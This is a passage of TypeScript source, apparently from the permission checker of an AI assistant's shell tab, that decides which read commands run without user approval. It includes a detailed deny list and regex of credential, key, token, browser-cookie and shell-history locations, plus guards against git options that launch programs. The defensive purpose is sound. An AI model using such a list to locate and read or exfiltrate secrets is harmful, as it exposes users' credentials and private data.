export function gitReadOk(w: readonly Word[], cwd: string, runsPrograms: (folder: string) => boolean = gitRunsPrograms): boolean {
  const sub = w[1]?.value
  if (!sub || !GIT_READS.has(sub)) return false
  if (gitLongRefused(sub, w.slice(2).map((x) => x.value))) return false
  if (sub === 'branch' && w.slice(2).some((x) => !/^(-a|-r|-l|--list|-v|-vv|--all|--remotes|--verbose|--show-current|--no-color|--color|--no-column|-i|--ignore-case)$/.test(x.value))) return false
  if (w.slice(2).some((x) => /^--output(=|$)|^-o$|^--ext-diff$|^--textconv$|^--exec/.test(x.value))) return false
  // a signature check runs gpg (or ssh-keygen): `--show-signature`, and %G placeholders in a format (review of #1035)
  if (w.slice(2).some((x) => /signature/i.test(x.value) || x.value.includes('%G'))) return false
  // branch's --sort and --format take ref-filter atoms (%(signature), sort=signature run gpg or gpgsm by the object's
  // content; third review of #1035): never with no click
  if (sub === 'branch' && w.slice(2).some((x) => /^--(sort|format)(=|$)/.test(x.value))) return false
  if (sub === 'branch' && w.slice(2).some((x) => GIT_BRANCH_WRITES.test(x.value) || !x.value.startsWith('-'))) return false
  // every git read (re-audit 2026-12-03 P2-2: `git status` runs a clean filter on a changed file); the repository's
  // hooks, submodule walks and transports are turned off for these runs by the AI tab's environment (gitSeal)
  if (runsPrograms(cwd)) return false
  return true
}

function readOnly(n: Normal, p: Part, gitAfterCd: boolean, cwd: string, gitFolder: string = cwd): boolean {
  const w = n.words
  if (!w.length || n.unsafeEnv) return false
  const c = w[0]!
  if (c.quoted) return false
  if (wrapperWrites(n)) return false
  // a part that writes is never read-only (Claude Code checks redirect targets as writes)
  if (p.redirects.some((r) => r.target && r.target.value !== '/dev/null')) return false
  if (p.redirects.some((r) => r.op.startsWith('<') && r.target)) return false
  // an unquoted glob could expand to a flag
  if (w.slice(1).some((x) => x.glob)) return false
  if (c.value === 'git') return !gitAfterCd && gitReadOk(w, gitFolder)
  if (!READ_ONLY.has(c.value)) return false
  if (!roFlagsOk(c.value, w.slice(1))) return false
  // grep -r reads what it finds: the secret files under it left out by the line's excludes (secretsLeftOut)
  if (!contentWalkSafe(w, cwd, cwd)) return false
  if (c.value === 'diff' && !diffOperandsOk(w.slice(1), cwd)) return false
  if (c.value === 'which' && w.slice(1).some((x) => /^(-i|--read-alias|--read-functions|--tty-only)$/.test(x.value))) return false
  if (c.value === 'cd' && (w.length !== 2 || w[1]!.value === '-' || w[1]!.value.startsWith('-'))) return false
  return true
}

/** Does a read-only command name a path (an operand that is not a flag or a number; grep's first is its pattern)? Its
 * paths are checked before the line runs, so after a part that is not read-only (a build may turn `out` into a link
 * outside the folder) it is not a no-click read (security review of #1141). git keeps its own checks (it does not
 * follow a link out of its repository); pwd, echo and which name no file. */
function roTakesPath(n: Normal): boolean {
  const w = n.words
  const c = w[0]?.value
  if (!c || c === 'git' || c === 'pwd' || c === 'echo' || c === 'which') return false
  const ops = w.slice(1).filter((x) => !x.value.startsWith('-') && !/^\d+$/.test(x.value))
  return c === 'grep' ? ops.length > 1 : ops.length > 0
}

// ------------------------------------------------------------------ free reads (docs/decisions/20261210-free-reads-like-claude-code.md)

/** Places in the home folder that hold keys, passwords, tokens, cookies or mail (relative to the home folder, `/`
 * separated, compared case-folded on every system): a read of them, a walk that holds them, or a `cd` into them asks.
 * One list for Mac, Linux and Windows (a path of another system's list is simply never there). */
export const SECRET_PLACES: readonly string[] = [
  '.ssh', '.gnupg', '.aws', '.azure', '.kube', '.docker', '.password-store', '.pki', '.mozilla', '.vault-token', '.terraform.d',
  '.netrc', '.git-credentials', '.npmrc', '.pypirc', '.pgpass', '.my.cnf', '.cargo/credentials', '.cargo/credentials.toml', '.gem/credentials',
  '.claude/.credentials.json', '.claude.json', '.codex/auth.json', '.zsh_history', '.bash_history', '.history', '.sh_history', '.python_history', '.node_repl_history',
  '.psql_history', '.mysql_history', '.lesshst', '.viminfo', '.tfx', '.wrangler', '.vercel', '.fly', '.supabase', '.stripe', '.netlify', '.heroku', '.config/glab-cli',
  '.config/trina', '.config/gws', '.config/configstore', '.config/stripe', '.config/netlify', '.config/vercel', '.config/heroku', '.config/hub', '.config/Slack',
  '.config/discord', '.config/Code/User/globalStorage', '.config/Cursor/User/globalStorage', '.local/share/password-store', '.terraformrc', '.boto', '.s3cfg',
  '.config/.wrangler', '.local/share/fish/fish_history', '.config/fish/fish_history', '.zhistory', '.zsh_sessions', '.config/rclone', '.oci', '.config/sops', '.config/hcloud', '.config/doctl',
  '.config/gcloud', '.config/gh', '.config/op', '.config/google-chrome', '.config/chromium', '.config/BraveSoftware', '.config/microsoft-edge', '.config/vivaldi',
  '.local/share/keyrings',
  // Mac
  'Library/Keychains', 'Library/Cookies', 'Library/Mail', 'Library/Messages', 'Library/Safari', 'Library/Containers/com.apple.Safari',
  'Library/Application Support/Google/Chrome', 'Library/Application Support/Chromium', 'Library/Application Support/BraveSoftware',
  'Library/Application Support/Microsoft Edge', 'Library/Application Support/Arc', 'Library/Application Support/Firefox',
  'Library/Application Support/Vivaldi', 'Library/Application Support/com.apple.TCC', 'Library/Application Support/1Password',
  'Library/Preferences/.wrangler', 'Library/Application Support/Claude', 'Library/Application Support/Slack', 'Library/Application Support/discord', 'Library/Application Support/Code/User/globalStorage',
  'Library/Application Support/Cursor/User/globalStorage', 'Library/Application Support/Signal', 'Library/Application Support/Telegram Desktop',
  'Library/Application Support/KakaoTalk', 'Library/Group Containers', 'Library/Containers/com.tinyspeck.slackmacgap', 'Library/Containers/com.apple.mail',
  // Windows
  'AppData/Local/Google/Chrome/User Data', 'AppData/Local/Chromium', 'AppData/Local/Microsoft/Edge/User Data', 'AppData/Local/BraveSoftware',
  'AppData/Roaming/Mozilla', 'AppData/Roaming/Opera Software', 'AppData/Roaming/Microsoft/Credentials', 'AppData/Local/Microsoft/Credentials',
  'AppData/Roaming/Microsoft/Protect', 'AppData/Local/Microsoft/Vault', 'AppData/Roaming/Microsoft/Crypto',
  'AppData/Roaming/Slack', 'AppData/Roaming/discord', 'AppData/Roaming/Code/User/globalStorage', 'AppData/Roaming/Cursor/User/globalStorage',
  'AppData/Roaming/Signal', 'AppData/Roaming/Telegram Desktop', 'AppData/Local/Kakao', 'AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine',
]

/** file names that hold secrets wherever they are: `.env` and `.env.*` (not the examples), credentials, keys and
 * certificates with their private part, ssh keys, password files, OAuth client files and saved tokens (`client_secret_*.json`,
 * `token.json`, a Firebase `<project>-firebase-adminsdk-*.json`; the data files only, not code named so) */
const SECRET_NAME = /^(\.env(\.(?!(example|sample|template|dist|defaults)$)[^/]*)?|(.*[._-])?credentials(?!.*\.(ts|tsx|js|jsx|mjs|cjs|py|rb|go|rs|java|kt|swift|cs|php|md|mdx|html|css|scss|map|br|gz|snap|sql|sh|ps1|svg|png|jpg|webp|lock)$)([._-].*)?|id_(rsa|ed25519|ecdsa|dsa|ecdsa_sk|ed25519_sk)([._-].*)?|\.netrc|_netrc|\.git-credentials|\.npmrc|\.pypirc|\.pgpass|\.htpasswd|secrets?\.(json|ya?ml|toml|env)|\.dev\.vars|credential\.json|service[-_]?account.*\.json|.*firebase-adminsdk.*\.json|client_secret.*\.json|token\.json|.*sa[-_]key.*\.json|credentials\w*\.(json|ya?ml|toml|ini|csv|xml|txt|env|key|enc)|.*\.tfvars(\.json)?|terraform\.tfstate.*|.*\.(pem|key|p12|pfx|keystore|jks|kdbx|ppk|asc|gpg))$/i

const slashes = (p: string) => p.replace(/\\/g, '/')
const fold = (p: string) => slashes(p).toLowerCase().replace(/\/+$/, '')
/** `p` is `base` or under it, case-folded, `\` and `/` alike */
const underFold = (p: string, base: string) => { const a = fold(p); const b = fold(base); return a === b || a.startsWith(b + '/') }

/** the secret places as absolute paths for this home folder, and the extra ones (the app's own data folder) */
export function secretRoots(home: string, extra: readonly string[] = []): string[] {
  return [...SECRET_PLACES.map((s) => slashes(home).replace(/\/+$/, '') + '/' + s), ...extra]
}

/** Is `abs` a secret place, inside one, or a file with a secret's name? (by the path as given; callers check the
 * real path too) */
export function secretPath(abs: string, roots: readonly string[]): boolean {
  if (roots.some((r) => underFold(abs, r))) return true
  // folders named after a tool's sign-in with a suffix (`~/.config/gws-claude-…`)
  if (/\/\.config\/gws[^/]*(\/|$)/i.test(slashes(abs))) return true
  return secretName(abs)
}

/** A secret's file by its name (the last step of `abs`): an armored `.asc` that starts as a public key or a signature
 * is not (read from its first line), any other `.asc` is */
function secretName(abs: string): boolean {
  const last = slashes(abs).split('/').filter(Boolean).pop() ?? ''
  if (!SECRET_NAME.test(last)) return false
  // an armored `.asc`: public (a key or a signature) when it starts as one and holds no private key anywhere; a file up
  // to 1 MB, a regular one (through a link by where it goes), read in chunks; anything else counts
  if (/\.asc$/i.test(last)) {
    try {
      const st = statSync(abs)
      if (st.isFile() && st.size <= 1_000_000) {
        const fd = openSync(abs, 'r')
        try {
          const b = Buffer.alloc(64 * 1024)
          let text = ''
          for (let at = 0; at < st.size;) { const n = readSync(fd, b, 0, b.length, at); if (n <= 0) break; text += b.subarray(0, n).toString('latin1'); at += n }
          if (/^-----BEGIN PGP (PUBLIC KEY BLOCK|SIGNATURE)-----/.test(text) && !/PRIVATE KEY/.test(text)) return false
        } finally { closeSync(fd) }
      }
    } catch { /* not readable here: a secret */ }
  }
  return true
}

/** Does a walk that starts at `root` reach a secret place (one of them is inside it), or start at the home folder or
 * above it? */
function walkReachesSecret(root: string, home: string, roots: readonly string[]): boolean {
  if (underFold(home, root)) return true
  return roots.some((r) => underFold(r, root))
}

/** The real path of `abs`, or of its deepest folder that is there with the rest added (a file not there yet: a read
 * fails on it anyway); null when it cannot be told. */
function realOrAbove(abs: string): string | null {
  let cur = abs
  const rest: string[] = []
  for (let guard = 0; guard < 256; guard++) {
    try { return join(realpathSync(cur), ...rest.reverse()) } catch (e) {
      if ((e as NodeJS.ErrnoException)?.code !== 'ENOENT' && (e as NodeJS.ErrnoException)?.code !== 'ENOTDIR') return null
    }
    // something is there that does not resolve (a link to nothing, or to a place not there yet): where it would lead
    // is not known here
    try { lstatSync(cur); return null } catch { /* not there: its folder decides */ }
    const up = dirname(cur)
    if (up === cur) return null
    rest.push(cur.slice(up.length).replace(/^[\\/]+/, ''))
    cur = up
  }
  return null
}

/** A path a read may open with no click: in the home folder by its real path, and neither it (as written) nor its real
 * path a secret place or a secret's file (a link `~/notes -> ~/.ssh` is read by where it goes). */
function readablePath(abs: string, home: string, roots: readonly string[]): boolean {
  if (secretPath(abs, roots)) return false
  const real = realOrAbove(abs)
  let realHome = home
  try { realHome = realpathSync(home) } catch { /* as given */ }
  if (!real || !within(real, realHome)) return false
  return !secretPath(real, roots) && (realHome === home || !secretPath(real, secretRoots(realHome)))
}

/** the read commands that run anywhere in the home folder with no click (beside cd, echo, pwd, which, diff, git) */
const FREE_READ = new Set(['ls', 'cat', 'head', 'tail', 'wc', 'grep', 'egrep', 'fgrep', 'rg', 'find', 'stat', 'file', 'du', 'pwd', 'echo', 'cd', 'which', 'diff', 'basename', 'dirname', 'realpath', 'sort', 'uniq', 'cut', 'tr', 'git'])
/** the ones that name no file (their words are text, never opened) */
const NO_FILES = new Set(['echo', 'pwd', 'which', 'basename', 'dirname', 'tr'])
/** the flags the free reads may take, beside RO_FLAGS (ls, grep, du, wc, diff): what each is known to do, never "all
 * but the bad ones". Not: rg -L/--follow (walks through links), -z/--search-zip and --pre (run programs); file -z
 * (decompressors), -C (writes a file), -f (names from a file); sort -o, -T, --compress-program, --files0-from;
 * find -L/-follow and every action (FIND_ACTIONS). */
const FREE_FLAGS: Record<string, { short: string; valued?: string; long: RegExp }> = {
  cat: { short: 'AbeEnstTuvl', long: /^--(show-all|number-nonblank|show-ends|number|squeeze-blank|show-tabs|show-nonprinting)$/ },
  head: { short: 'qvz', valued: 'nc', long: /^--(lines=-?\d+[a-zA-Z]*|bytes=-?\d+[a-zA-Z]*|quiet|silent|verbose|zero-terminated)$/ },
  tail: { short: 'qvzfFr', valued: 'nc', long: /^--(lines=\+?\d+[a-zA-Z]*|bytes=\+?\d+[a-zA-Z]*|quiet|silent|verbose|zero-terminated|follow(=(name|descriptor))?|retry|sleep-interval=\d+)$/ },
  rg: { short: 'iSswxvnNlcoqFHIhapP0bjUu', valued: 'mMABCtTgefjEdr', long: /^--(ignore-case|smart-case|case-sensitive|word-regexp|line-regexp|invert-match|line-number|no-line-number|files-with-matches|files-without-match|count|count-matches|only-matching|quiet|fixed-strings|hidden|no-ignore|no-ignore-vcs|no-ignore-parent|no-heading|heading|with-filename|no-filename|vimgrep|json|files|type-list|multiline|multiline-dotall|pcre2|text|binary|stats|trim|null|column|no-messages|no-config|passthru|byte-offset|crlf|no-unicode|unrestricted|one-file-system|pretty|(sort|sortr)=[a-z]+|(max-count|max-depth|max-columns|context|after-context|before-context|threads)=\d+|(type|type-not)=[\w-]+|(glob|iglob|regexp|replace|colors)=.*|(color|encoding|max-filesize)=[\w-]+)$/ },
  stat: { short: 'LlnqrsxF', valued: 'fct', long: /^--((format|printf)=.*|dereference|file-system|terse)$/ },
  file: { short: 'bihLkNnprsD0', long: /^--(brief|mime|mime-type|mime-encoding|dereference|no-dereference|keep-going|raw|print0|no-pad|special-files|extension|apple)$/ },
  realpath: { short: 'eEmLPqsz', long: /^--(canonicalize-existing|canonicalize-missing|logical|physical|quiet|strip|no-symlinks|zero)$/ },
  sort: { short: 'bdfgiMhnRrVsuzc', valued: 'ktS', long: /^--(ignore-leading-blanks|dictionary-order|ignore-case|general-numeric-sort|ignore-nonprinting|month-sort|human-numeric-sort|numeric-sort|reverse|version-sort|stable|unique|zero-terminated|check|(key|field-separator)=.*|buffer-size=\w+|parallel=\d+)$/ },
  uniq: { short: 'cdDuiz', valued: 'fsw', long: /^--(count|repeated|all-repeated(=\w+)?|unique|ignore-case|zero-terminated|(skip-fields|skip-chars|check-chars)=\d+|group(=\w+)?)$/ },
  cut: { short: 'snz', valued: 'bcfd', long: /^--((bytes|characters|fields|delimiter|output-delimiter)=.*|only-delimited|complement|zero-terminated)$/ },
  egrep: RO_FLAGS.grep!, fgrep: RO_FLAGS.grep!,
}
/** find's tests and options that take no value / one value (a pattern, a number, a type); `-newer` and its kin take a
 * file, checked as a path */
const FIND_PLAIN = new Set(['-print', '-print0', '-prune', '-depth', '-empty', '-true', '-false', '-xdev', '-mount', '-readable', '-writable', '-executable', '-nouser', '-nogroup', '-quit', '-ls', '-not', '-a', '-o', '-and', '-or', '-d', '-x', '-daystart', '-noleaf', '-ignore_readdir_race', '-P', '-E', '-s', '(', ')', '!', ','])
const FIND_VALUED = new Set(['-name', '-iname', '-path', '-ipath', '-wholename', '-iwholename', '-regex', '-iregex', '-lname', '-ilname', '-type', '-xtype', '-size', '-mtime', '-mmin', '-atime', '-amin', '-ctime', '-cmin', '-Btime', '-Bmin', '-perm', '-user', '-group', '-uid', '-gid', '-links', '-inum', '-maxdepth', '-mindepth', '-printf', '-regextype', '-fstype', '-newermt', '-newerct', '-newerat', '-newerBt'])
const FIND_FILE = new Set(['-newer', '-anewer', '-cnewer', '-samefile', '-newermm', '-newercm', '-neweram', '-newerBm'])

/** flags of a free read are all on its lists (RO_FLAGS or FREE_FLAGS); commands with no list take any flag */
function freeFlagsOk(cmd: string, words: Word[]): boolean {
  if (RO_FLAGS[cmd]) return roFlagsOk(cmd, words)
  const f = FREE_FLAGS[cmd]
  if (!f) return true
  for (const w of words) {
    const v = w.value
    if (v === '--') break
    if (!v.startsWith('-') || v === '-') continue
    if (v.startsWith('--')) { if (!f.long.test(v)) return false; continue }
    for (let i = 1; i < v.length; i++) {
      const ch = v[i]!
      if (f.valued?.includes(ch)) break
      if (/\d/.test(ch) && (cmd === 'head' || cmd === 'tail' || cmd === 'egrep' || cmd === 'fgrep')) continue
      if (!f.short.includes(ch)) return false
    }
  }
  return true
}

/** the words of a part that a free read opens as files (its operands, a flag's `=value`, paths inside words) and, for
 * a walk, where it starts; null when it cannot be told */
function readTargets(cmd: string, words: Word[]): { paths: string[]; walk: boolean; roots: string[] } | null {
  const rest = words.slice(1)
  const paths: string[] = []
  const operands: string[] = []
  let names = false
  // grep and rg: the first operand is the pattern, unless it was given with -e / -f / --regexp (or rg --files)
  const patternGiven = (cmd === 'grep' || cmd === 'egrep' || cmd === 'fgrep' || cmd === 'rg') && (rest.some((w) => /^(-[a-zA-Z]*[ef]|--regexp(=|$)|--file(=|$))/.test(w.value)) || (cmd === 'rg' && rgListsFiles(words)))
  let skipPattern = (cmd === 'grep' || cmd === 'egrep' || cmd === 'fgrep' || cmd === 'rg') && !patternGiven
  if (cmd === 'find') {
    // start points first, then the expression
    let k = 0
    for (; k < rest.length; k++) {
      const v = rest[k]!.value
      if (v.startsWith('-') || v === '(' || v === ')' || v === '!' || v === ',') break
      operands.push(v)
    }
    for (; k < rest.length; k++) {
      const v = rest[k]!.value
      if (FIND_ACTIONS.test(v) || /^-(L|H|follow)$/.test(v)) return null
      if (FIND_PLAIN.has(v)) continue
      if (FIND_VALUED.has(v)) { if (k + 1 >= rest.length) return null; k++; continue }
      if (FIND_FILE.has(v)) { if (k + 1 >= rest.length) return null; paths.push(rest[++k]!.value); continue }
      return null
    }
    return { paths: [...paths, ...operands], walk: true, roots: operands }
  }
  // a valued short flag's value (`-A 12`, `-m 5`, `-t ts`, `-e pat`, `-f file`) is the next word
  const valued = (cmd === 'grep' || cmd === 'egrep' || cmd === 'fgrep' ? RO_FLAGS.grep! : RO_FLAGS[cmd] ?? FREE_FLAGS[cmd])?.valued ?? ''
  for (let k = 0; k < rest.length; k++) {
    const w = rest[k]!
    const v = w.value
    if (!names && v === '--') { names = true; continue }
    if (!names && v.startsWith('-') && v !== '-') {
      const eq = v.indexOf('=')
      if (v.startsWith('--')) {
        // (a name pattern of grep or rg is not a file it opens)
        if (eq > 0 && !NAME_PATTERN_OPT.test(v)) paths.push(...embedded(v).paths, v.slice(eq + 1))
        // rg --file / grep --file name a file; --regexp a pattern
        if (/^--(file|regexp)$/.test(v) && rest[k + 1]) { if (v === '--file') paths.push(rest[k + 1]!.value); k++ }
        continue
      }
      // -A12, -m5, -fFILE: the value in the word; -A 12: the next word
      const at = [...v.slice(1)].findIndex((ch) => valued.includes(ch))
      if (at >= 0) {
        const own = v.slice(at + 2)
        const value = own !== '' ? own : rest[++k]?.value ?? ''
        // -f / --file: patterns from a file (opened); -e: a pattern; the rest: numbers, types, globs
        if (v[at + 1] === 'f' && (cmd === 'grep' || cmd === 'egrep' || cmd === 'fgrep' || cmd === 'rg')) paths.push(value)
      }
      continue
    }
    if (skipPattern) { skipPattern = false; continue }
    operands.push(v)
  }
  const walks = cmd === 'rg' || cmd === 'du' || ((cmd === 'grep' || cmd === 'egrep' || cmd === 'fgrep') && rest.some((w) => /^-[a-zA-Z]*[rR]/.test(w.value) || w.value === '--recursive')) || (cmd === 'ls' && rest.some((w) => /^-[a-zA-Z]*R/.test(w.value) || w.value === '--recursive'))
  // uniq's second operand is a file it WRITES
  if (cmd === 'uniq' && operands.length > 1) return null
  return { paths: [...paths, ...operands], walk: walks, roots: operands }
}

/** git's options before its subcommand that only change where it runs or how it prints */
const GIT_FREE_GLOBAL = /^(--no-pager|-P|--no-optional-locks|--literal-pathspecs|--no-replace-objects|--glob-pathspecs|--noglob-pathspecs|--icase-pathspecs)$/
/** the git reads that run anywhere in the home folder with no click (a repository whose own config starts no program:
 * gitRunsPrograms; the run is sealed: gitSeal) */
const GIT_FREE_READS = new Set(['status', 'log', 'diff', 'show', 'branch', 'rev-parse', 'rev-list', 'remote', 'ls-files', 'ls-tree', 'blame', 'describe', 'tag'])

/** the folder of the repository git would use from `dir` (the nearest `.git` above it, never the home folder or above);
 * null when there is none (outside a repository `git diff` compares any two files or folders: security review of this
 * change) or it is not certain */
function gitRootOf(dir: string, home: string): string | null {
  let real: string
  try { real = realpathSync(dir) } catch { return null }
  for (let d = real; ; d = dirname(d)) {
    if (bareLike(d)) return null
    if (exists(join(d, '.git'))) return homeOrAbove(d, home) ? null : d
    if (dirname(d) === d) return null
  }
}

/** A git read anywhere in the home folder: `git [-C dir]… [plain options] <read> …`. The folder git runs in (after
 * `-C`), or null when it is not a free read. */
function gitFreeRead(w: Word[], cwd: string, home: string, roots: readonly string[], runsPrograms: (folder: string) => boolean): string | null {
  let dir = cwd
  let i = 1
  while (i < w.length && w[i]!.value.startsWith('-')) {
    const v = w[i]!.value
    if (v === '-C') {
      const t = w[i + 1]
      if (!t || t.value === '' || t.glob) return null
      dir = absOf(t.value, dir, home)
      i += 2
      continue
    }
    if (GIT_FREE_GLOBAL.test(v)) { i++; continue }
    return null
  }
  const sub = w[i]?.value
  if (!sub || !GIT_FREE_READS.has(sub)) return null
  const args = w.slice(i + 1).map((x) => x.value)
  if (!readablePath(dir, home, roots)) return null
  if (args.some((v) => /^--output(=|$)|^-o$|^--ext-diff$|^--textconv$|^--exec|^--no-index$|^--open-files-in-pager|^-O/.test(v))) return null
  if (gitLongRefused(sub, args)) return null
  // branch: a list only, by an exact short list of its flags
  if (sub === 'branch' && args.some((v) => !/^(-a|-r|-l|--list|-v|-vv|--all|--remotes|--verbose|--show-current|--no-color|--color|--contains|--no-contains|--merged|--no-merged|--points-at|--column|--no-column|--abbrev=\d+|--no-abbrev|-i|--ignore-case)$/.test(v) && !/^[0-9a-f]{4,40}$|^HEAD(~\d+)?$/i.test(v))) return null
  // a signature check runs gpg (or ssh-keygen); ref-filter --sort/--format atoms can too (third review of #1035)
  if (args.some((v) => /signature/i.test(v) || v.includes('%G'))) return null
  if ((sub === 'branch' || sub === 'tag') && args.some((v) => /^--(sort|format)(=|$)/.test(v))) return null
  if (sub === 'branch' && args.some((v) => GIT_BRANCH_WRITES.test(v) || !v.startsWith('-'))) return null
  // tag: a list only (-l with patterns, or nothing); -v checks a signature, -d/-a/-s/-m/-f write
  if (sub === 'tag' && (args.some((v) => v.startsWith('-') && !/^(-l|--list|-n\d*)$/.test(v)) || (args.some((v) => !v.startsWith('-')) && !args.some((v) => v === '-l' || v === '--list')))) return null
  // remote: its names and addresses only (`remote show` and `remote update` reach the network; add, set-url, rm write)
  if (sub === 'remote' && !(args.length === 0 || (args.length === 1 && /^(-v|--verbose)$/.test(args[0]!)) || (args[0] === 'get-url' && args.slice(1).every((v) => /^(--push|--all)$/.test(v) || /^[A-Za-z0-9_][A-Za-z0-9_.-]*$/.test(v))))) return null
  // every path git is given (after `--`, a file for blame --contents or -S): in the home folder and no secret
  for (const v of args) {
    const inside = embedded(v.replace(/^~(?=\/|$)/, '').replace(/(^|\/)\.\.(?=\/|$)/g, '$1_'))
    if (inside.unsure) return null
    const eq = v.startsWith('-') && v.includes('=') ? [v.slice(v.indexOf('=') + 1)] : []
    for (const x of [v, ...eq, ...inside.paths]) {
      if (!x || x.startsWith('-')) continue
      // every word that names something there or looks like a path, relative ones too (a link in the repository to a
      // secret place is followed by git: `blame --contents link/config`), and a folder holds no secret place
      if (!(isAbsolute(x) || x === '~' || x.startsWith('~/') || x.includes('/') || SECRET_NAME.test(x.split('/').pop() ?? '') || pathLike(x, dir))) continue
      const abs = absOf(x, dir, home)
      if (!readablePath(abs, home, roots)) return null
      const real = realOrAbove(abs)
      if (walkReachesSecret(abs, home, roots) || !real || walkReachesSecret(real, home, roots)) return null
    }
  }
  const root = gitRootOf(dir, home)
  if (!root || runsPrograms(root)) return null
  return dir
}

export interface FreeReadAt {
  home: string
  /** the secret places as absolute paths (secretRoots) */
  roots: readonly string[]
  /** a git read in a repository: would its config start a program (gitRunsPrograms; tests give their own) */
  gitRunsPrograms?: (folder: string) => boolean
}

/** Is this part a read that runs anywhere in the home folder with no click (Claude Code's Read, Grep and Glob, and its
 * read-only Bash)? Every file it opens, and where a walk starts, is in the home folder by its real path and no secret
 * place; a walk that reads what it finds never starts at the home folder or above it, or in a folder that holds a
 * secret place (a walk that lists names may: docs/decisions/20261215-chat-any-folder.md). Nothing it
 * writes (no redirect but /dev/null and copies of stdout and stderr, no input from a file), no glob (it could expand
 * to a flag, or through a link). The new folder for `cd` (its real path), '' for any other read, null: not a free
 * read. */
function freeRead(n: Normal, p: Part, cwd: string, at: FreeReadAt): string | null {
  const w = n.words
  if (!w.length || n.unsafeEnv) return null
  const c = w[0]!
  if (c.quoted || !FREE_READ.has(c.value)) return null
  if (wrapperWrites(n)) return null
  if (p.redirects.some((r) => r.target && r.target.value !== '/dev/null')) return null
  if (p.redirects.some((r) => r.op.startsWith('<') && r.target)) return null
  if (w.slice(1).some((x) => x.glob)) return null
  if (never(n, p.piped, cwd)) return null
  const cmd = c.value
  const runs = at.gitRunsPrograms ?? gitRunsPrograms
  if (cmd === 'git') return gitFreeRead(w, cwd, at.home, at.roots, runs) === null ? null : ''
  if (!freeFlagsOk(cmd, w.slice(1))) return null
  if (cmd === 'diff' && (w.slice(1).some((x) => /^-[a-zA-Z]*r|^--recursive$/.test(x.value)) || !diffOperandsOk(w.slice(1), cwd))) return null
  if (cmd === 'which' && w.slice(1).some((x) => /^(-i|--read-alias|--read-functions|--tty-only)$/.test(x.value))) return null
  if (cmd === 'cd') {
    if (w.length !== 2 || w[1]!.value === '-' || w[1]!.value.startsWith('-')) return null
    const to = absOf(w[1]!.value, cwd, at.home)
    if (!readablePath(to, at.home, at.roots)) return null
    try { return realpathSync(to) } catch { return null }
  }
  // the wrappers' own words (`timeout 5`, `nice -n 5`): no path among them
  if (n.wrapperArgs.some((x) => pathLike(x.value, cwd))) return null
  if (NO_FILES.has(cmd)) return ''
  // where it runs is in the home folder too (`ls` alone lists it, a walk with no folder named starts there)
  if (!readablePath(cwd, at.home, at.roots)) return null
  const t = readTargets(cmd, w)
  if (!t) return null
  for (const v of t.paths) {
    if (v === '' || v === '-') continue
    // the word as a path (`~/x`, `../x` and links resolved: readablePath), then paths written inside it (`a:b`,
    // `x=~/y`); a `~` or `..` inside a word, past its start, is not read here
    if ((pathLike(v, cwd) || SECRET_NAME.test(v)) && !readablePath(absOf(v, cwd, at.home), at.home, at.roots)) return null
    const inside = embedded(v.replace(/^~(?=\/|$)/, '').replace(/(^|\/)\.\.(?=\/|$)/g, '$1_'))
    if (inside.unsure) return null
    for (const x of inside.paths) {
      if (!(isAbsolute(x) || pathLike(x, cwd) || SECRET_NAME.test(x))) continue
      if (!readablePath(absOf(x, cwd, at.home), at.home, at.roots)) return null
    }
  }
  // a walk that only lists names (find, du, ls -R, rg --files) runs anywhere in the home folder, the home folder itself
  // too: it opens no file (docs/decisions/20261215-chat-any-folder.md); where it starts was checked above
  if (t.walk && readsWhatItFinds(w)) {
    // a walk that reads what it finds (grep -r, rg, not rg --files): the secret files under it must be left out by the
    // line's own excludes (`grep --exclude=.env`, `rg -g '!.env'`), else asked (final security review of #1345: a
    // `grep -rn SECRET .` read `.env`). rg leaves hidden files out unless told otherwise. It never starts at the home
    // folder or in a folder that holds a secret place.
    for (const r of t.roots.length ? t.roots : [cwd]) {
      const abs = r === cwd ? cwd : absOf(r, cwd, at.home)
      const real = realOrAbove(abs)
      if (walkReachesSecret(abs, at.home, at.roots) || !real || walkReachesSecret(real, at.home, at.roots)) return null
    }
    if (!contentWalkSafe(w, cwd, at.home)) return null
  }
  return ''
}

/** A walk that reads what it finds: `grep -r` (`-R`, `--recursive`), or `rg` but `rg --files` (find, du and ls -R list
 * names only) */
function readsWhatItFinds(w: readonly Word[]): boolean {
  const cmd = w[0]?.value ?? ''
  const grep = cmd === 'grep' || cmd === 'egrep' || cmd === 'fgrep'
  return (grep && w.slice(1).some((x) => /^-[a-zA-Z]*[rR]/.test(x.value) || /^--(recursive|dereference-recursive)$/.test(x.value))) || (cmd === 'rg' && !rgListsFiles(w))
}

/** what may stand beside `rg --files` and keep it a listing (a search-mode flag after it, such as --json, -l, -c or
 * -e, switches rg back to reading files: the last mode wins). Short ones, the valued short ones (a glob, a type, a
 * depth), and the long ones (with their values after `=`, or the valued ones taking the next word) */
const RG_LIST_SHORT = 'u0'
const RG_LIST_SHORT_VALUED = 'gtTd'
const RG_LIST_LONG = /^--(files|hidden|no-hidden|no-ignore|no-ignore-vcs|no-ignore-parent|no-ignore-dot|no-ignore-global|no-ignore-exclude|no-ignore-files|unrestricted|null|one-file-system|no-messages|no-config|(glob|iglob|type|type-not|max-depth|sort|sortr)=.*)$/
const RG_LIST_LONG_VALUED = /^--(glob|iglob|type|type-not|max-depth|sort|sortr)$/
/** Does `rg` list file names only: `--files` as a real flag (before `--`, never a valued flag's value), and nothing but
 * the flags above beside it (review of #1514: `rg -e --files -e key ~` and `rg --files --json -e . ~` read files) */
function rgListsFiles(w: readonly Word[]): boolean {
  let files = false
  for (let k = 1; k < w.length; k++) {
    const v = w[k]!.value
    if (v === '--') break
    if (!v.startsWith('-') || v === '-') continue
    if (v.startsWith('--')) {
      if (!RG_LIST_LONG.test(v)) return false
      if (v === '--files') files = true
      else if (RG_LIST_LONG_VALUED.test(v)) k++
      continue
    }
    // a short cluster (`-uu`, `-0`, `-g*.md`, `-g` then its glob): every letter allowed; a valued one takes the rest
    // of the word, or the next word when nothing is left
    const letters = v.slice(1)
    for (let i = 0; i < letters.length; i++) {
      const ch = letters[i]!
      if (RG_LIST_SHORT_VALUED.includes(ch)) { if (i === letters.length - 1) k++; break }
      if (!RG_LIST_SHORT.includes(ch)) return false
    }
  }
  return files
}

/** A walk that reads what it finds (`grep -r`, `rg` but `rg --files`): every secret file under each start left out
 * (secretsLeftOut). True for any other part. Checked for free reads, the read-only set and saved rules alike. */
function contentWalkSafe(w: readonly Word[], cwd: string, home: string): boolean {
  const cmd = w[0]?.value ?? ''
  if (!readsWhatItFinds(w)) return true
  const t = readTargets(cmd, [...w])
  if (!t) return false
